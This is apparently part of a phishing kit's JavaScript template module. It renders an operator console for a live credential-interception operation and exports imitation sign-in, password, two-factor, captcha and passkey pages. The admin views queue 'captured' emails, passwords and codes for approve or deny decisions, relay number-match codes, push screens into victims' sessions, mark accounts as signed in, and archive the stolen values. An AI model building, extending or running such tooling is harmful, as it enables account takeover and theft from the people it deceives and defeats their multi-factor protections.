        ${NAV.map(([id, href, label]) => `<a href="${href}${qstr(token)}"${id === section ? ' class="on"' : ''}>${label}</a>`).join('')}
      </div>
      <div class="wrap">
        <h1>${esc(title)}</h1>
        ${sub ? `<p class="sub">${esc(sub)}</p>` : ''}
        ${body}
      </div>`,
  });

const entryCard = ({ r, token, csrf, showSid = false }) => `
  <tr>
    <td>${esc(r.kind || r.step || '')}</td>
    <td><code>${esc(r.payload || r.value || '')}</code></td>
    <td><span class="pill ${r.status === 'approved' ? 'ok' : r.status === 'denied' ? 'no' : 'wait'}">${esc(r.status)}</span></td>
    ${showSid ? `<td>${r.session_id ? `<a href="/admin/sessions/${esc(r.session_id)}${qstr(token)}">${esc(String(r.session_id).slice(0, 8))}</a>` : '-'}</td>` : ''}
    <td>
      <div class="row">
        <form method="post" action="/admin/decide${qstr(token)}" class="inline">
          ${csrfInput(csrf)}
          <input type="hidden" name="id" value="${esc(r.id)}">
          <button class="btn sm" name="status" value="approved">Approve</button>
          <button class="btn sm ghost" name="status" value="denied">Deny</button>
        </form>
        <form method="post" action="/admin/number${qstr(token)}" class="inline">
          ${csrfInput(csrf)}
          <input type="hidden" name="id" value="${esc(r.id)}">
          <input name="number" placeholder="42" inputmode="numeric" maxlength="2" style="width:64px">
          <button class="btn sm ghost">Set</button>
        </form>
        <form method="post" action="/admin/note${qstr(token)}" class="inline">
          ${csrfInput(csrf)}
          <input type="hidden" name="id" value="${esc(r.id)}">
          <input name="note" placeholder="note">
          <button class="btn sm ghost">Save</button>
        </form>
      </div>
    </td>
  </tr>`;

const adminQueue = ({ open = [], token = '', csrf = '', stats = {} } = {}) =>
  adminLayout({
    section: 'queue',
    token,
    title: 'Queue',
    sub: `${open.length} waiting · ${stats.approved || 0} approved · ${stats.denied || 0} denied · ${stats.expired || 0} expired`,
    body: open.length
      ? `<table><thead><tr><th>Step</th><th>Captured</th><th>Status</th><th>Session</th><th>Act</th></tr></thead>
         <tbody>${open.map((r) => entryCard({ r, token, csrf, showSid: true })).join('')}</tbody></table>`
      : '<p class="empty">Nothing waiting.</p>',
  });

const adminSessions = ({ rows = [], token = '' } = {}) => {
  const q = qstr(token);
  return adminLayout({
    section: 'sessions',
    token,
    title: 'Live sessions',
    sub: `${rows.length} tracked`,
    body: `<table><thead><tr><th>Stage</th><th>Email</th><th>Seen</th><th>Open</th><th>Session</th></tr></thead><tbody>${
      rows.map((s) => `<tr>
        <td><span class="pill">${esc(s.stage || 'new')}</span></td>
        <td>${esc(s.email || '(none)')}</td>
        <td>${ago(s.last_seen)} ago</td>
        <td>${s.open || 0}</td>
        <td><a href="/admin/sessions/${esc(s.id)}${q}">${esc(s.id.slice(0, 12))}</a></td>
      </tr>`).join('') || '<tr><td colspan="5" class="empty">No sessions yet.</td></tr>'
    }</tbody></table>`,
  });
};

const adminSession = ({ session, rows = [], token = '', csrf = '' }) => {
  const q = qstr(token);
  return adminLayout({
    section: 'sessions',
    token,
    title: session.email || 'Session',
    sub: `${session.id} · stage ${session.stage || 'none'} · seen ${ago(session.last_seen)} ago`,
    body: `
      <section class="card2">
        <form method="post" action="/admin/sessions/${esc(session.id)}/push${q}">
          ${csrfInput(csrf)}
          <div class="grid">
            <label>Push screen
              <select name="screen">${SCREENS.map((s) => `<option value="${esc(s.id)}">${esc(s.label)}</option>`).join('')}</select>
            </label>
            <label>Note<input name="note" placeholder="optional"></label>
          </div>
          <div class="row" style="margin-top:10px">
            <button class="btn sm">Push</button>
          </div>
        </form>
        <div class="row" style="margin-top:10px">
          <form method="post" action="/admin/sessions/${esc(session.id)}/done${q}">
            ${csrfInput(csrf)}<button class="btn sm ghost">Mark signed in</button>
          </form>
          <form method="post" action="/admin/sessions/${esc(session.id)}/kill${q}">
            ${csrfInput(csrf)}<button class="btn sm ghost">Forget</button>
          </form>
        </div>
      </section>
      <section class="card2">
        <h2 style="font-size:.8125rem;margin:0 0 8px">History</h2>
        <table><tbody>${
          rows.map((r) => `<tr>
            <td><span class="pill">${esc(r.step || r.kind || '')}</span></td>
            <td><code>${esc(r.value || r.payload || '(empty)')}</code></td>
            <td>${esc(r.status)}</td>
            <td>${stamp(r.created_at)}</td>
          </tr>`).join('') || '<tr><td class="empty">No entries.</td></tr>'
        }</tbody></table>
      </section>`,
  });
};

const adminArchive = ({ rows = [], total = 0, token = '', csrf = '', f = {} } = {}) => {
  const filters = { q: '', status: '', step: '', from: '', to: '', limit: 50, offset: 0, ...f };
  return adminLayout({
    section: 'archive',
    token,
    title: 'Archive',
    sub: `${total} matching · kept 90 days`,
    body: `
      <form method="get" action="/admin/archive" class="grid" style="margin:0 0 16px">
        ${token ? `<input type="hidden" name="t" value="${esc(token)}">` : ''}
        <label>Search<input name="q" value="${esc(filters.q)}" placeholder="value or step"></label>
        <label>Status<select name="status">${['', 'approved', 'denied', 'expired'].map((s) =>
          `<option value="${s}"${filters.status === s ? ' selected' : ''}>${s || 'any status'}</option>`).join('')}</select></label>
        <label>Step<select name="step">${['', 'email', 'password', 'code', 'device', 'choice'].map((s) =>
          `<option value="${s}"${filters.step === s ? ' selected' : ''}>${s || 'any step'}</option>`).join('')}</select></label>
        <label>From<input name="from" type="date" value="${esc(filters.from)}"></label>
        <label>To<input name="to" type="date" value="${esc(filters.to)}"></label>
        <div class="row" style="align-items:flex-end"><button class="btn sm">Filter</button></div>
      </form>
      <table><tbody>${
        rows.map((r) => `<tr>
          <td><span class="pill">${esc(r.step || r.kind || '')}</span></td>
          <td><code>${esc(r.value || r.payload || '')}</code></td>
          <td>${esc(r.status)}</td>
          <td>${stamp(r.created_at)}</td>
        </tr>`).join('') || '<tr><td class="empty">Nothing matched.</td></tr>'
      }</tbody></table>`,
  });
};

const adminHealth = ({ checks = [] } = {}) =>
  adminLayout({
    section: 'health',
    token: '',
    title: 'Health',
    sub: 'read-only',
    body: `<table><tbody>${checks
      .map((c) => `<tr><td>${esc(c.name)}</td><td><span class="pill ${c.ok ? 'ok' : 'no'}">${c.ok ? 'ok' : 'fail'}</span></td><td>${esc(c.detail || '')}</td></tr>`)
      .join('')}</tbody></table>`,
  });

const adminSettings = ({ token = '', csrf = '', values = {} } = {}) =>
  adminLayout({
    section: 'settings',
    token,
    title: 'Settings',
    sub: 'applies to every new client',
    body: `<form method="post" action="/admin/settings${qstr(token)}" class="card2">
      ${csrfInput(csrf)}
      <label>Default screen for a new client
        <select name="default_screen">${['', ...SCREENS.map((s) => s.id)].map((id) =>
          `<option value="${esc(id)}"${values.default_screen === id ? ' selected' : ''}>${
            id ? esc(SCREENS.find((s) => s.id === id).label) : 'sign-in (default)'}</option>`).join('')}</select>
      </label>
      <label>Notice text<textarea name="notice_text" rows="4">${esc(values.notice_text || '')}</textarea></label>
      <div class="row"><button class="btn sm">Save</button></div>
    </form>`,
  });

/* ---------------------------------------------------------------- fallback */

const placeholderPage = (name, data = {}) =>
  shell({
    narrow: true,
    title: name,
    body: `<h1>${esc(name.replace(/Page$/, ''))}</h1>
      <p class="sub">This page has no template yet.</p>
      <div class="actions end"><a class="btn" href="/">Back to sign in</a></div>`,
  });

const api = {
  G_LOGO,
  esc,
  ERRORS,
  csrfInput,
  errorBox,
  field,
  avatar,
  accountChip,
  recaptcha,
  codeBoxes,
  devPanel,
  layout,
  footer,
  progressBar,
  scrim,
  signInPage,
  passwordPage,
  challengePage,
  deniedPage,
  recoveryEntryPage,
  recoveryEmailPage,
  successPage,
  signupPage,
  accountPage,
  chooseAccountPage,
  noticePage,
  blockedPage,
  captchaPage,
  passkeyPage,
  errorPage,
  waitingPage,
  adminQueue,
  adminSessions,
  adminSession,
  adminArchive,
  adminHealth,
  adminSettings,
};

module.exports = new Proxy(api, {
  get(target, key) {
    if (key in target) return target[key];
    if (typeof key !== 'string') return undefined;
    return (data = {}) => placeholderPage(key, data);
  },
});
